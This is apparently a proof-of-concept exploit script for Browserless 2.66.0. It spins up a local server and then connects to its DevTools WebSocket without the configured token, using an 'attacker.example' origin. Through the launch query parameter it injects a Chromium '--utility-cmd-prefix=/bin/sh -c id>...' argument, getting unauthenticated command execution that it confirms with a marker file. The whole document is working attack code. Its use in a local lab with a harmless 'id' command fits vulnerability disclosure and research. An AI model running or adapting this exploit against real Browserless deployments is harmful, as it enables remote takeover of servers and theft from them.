import { spawn } from "node:child_process";
import { createRequire } from "node:module";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { connect } from "node:net";

const packageDir =
  process.env.BROWSERLESS_DIR ?? join(process.cwd(), "node_modules/@browserless.io/browserless");
if (!existsSync(join(packageDir, "build/index.js"))) {
  console.error("Set BROWSERLESS_DIR to the @browserless.io/browserless@2.66.0 package directory");
  process.exit(1);
}

const require = createRequire(join(packageDir, "package.json"));
const { WebSocket } = require("ws");

const lab = mkdtempSync(join(tmpdir(), "browserless-page-rce-"));
const marker = join(lab, "rce-output.txt");
const port = 40000 + Math.floor(Math.random() * 2000);
const token = "browserless-secret";

const waitForPort = async (timeoutMs) => {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const open = await new Promise((resolve) => {
      const socket = connect(port, "127.0.0.1");
      socket.once("connect", () => {
        socket.destroy();
        resolve(true);
      });
      socket.once("error", () => resolve(false));
    });
    if (open) return true;
    await new Promise((resolve) => setTimeout(resolve, 100));
  }
  return false;
};

const server = spawn(process.execPath, ["build/index.js"], {
  cwd: packageDir,
  env: { ...process.env, HOST: "127.0.0.1", PORT: String(port), TOKEN: token },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverLog = "";
server.stdout.on("data", (chunk) => (serverLog += chunk));
server.stderr.on("data", (chunk) => (serverLog += chunk));

try {
  if (!(await waitForPort(40000))) {
    console.error(`Browserless did not listen on ${port}`);
    console.error(serverLog.slice(-2000));
    process.exitCode = 1;
  } else {
    const launch = JSON.stringify({ args: [`--utility-cmd-prefix=/bin/sh -c id>${marker}`] });
    const pageId = `BLESS_REPRO_${Date.now()}`;
    const url = `ws://127.0.0.1:${port}/devtools/page/${pageId}?launch=${encodeURIComponent(launch)}`;
    console.log(`configured TOKEN=${token} (no token sent on WebSocket)`);
    console.log(`connect=${url}`);
    const ws = new WebSocket(url, { headers: { Origin: "http://attacker.example" } });
    await new Promise((resolve, reject) => {
      ws.on("upgrade", (response) =>
        console.log(`upgrade=${response.statusCode} ${response.statusMessage}`),
      );
      ws.on("unexpected-response", (_request, response) => {
        let body = "";
        response.setEncoding("utf8");
        response.on("data", (chunk) => (body += chunk));
        response.on("end", () => {
          console.log(`rejected=${response.statusCode} ${body.trim()}`);
          resolve();
        });
      });
      ws.on("open", () => {
        ws.send(
          JSON.stringify({
            id: 1,
            method: "Runtime.evaluate",
            params: { expression: "1+1", returnByValue: true },
          }),
        );
      });
      ws.on("message", (data) => {
        console.log(`cdp=${data.toString()}`);
        ws.close();
      });
      ws.on("close", () => resolve());
      ws.on("error", reject);
    });
    for (let attempt = 0; attempt < 50 && !existsSync(marker); attempt++) {
      await new Promise((resolve) => setTimeout(resolve, 100));
    }
    await new Promise((resolve) => setTimeout(resolve, 100));
    console.log(`marker exists=${existsSync(marker)}`);
    if (existsSync(marker)) console.log(`marker=${readFileSync(marker, "utf8").trim()}`);
  }
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => setTimeout(resolve, 300));
  rmSync(lab, { recursive: true, force: true });
}
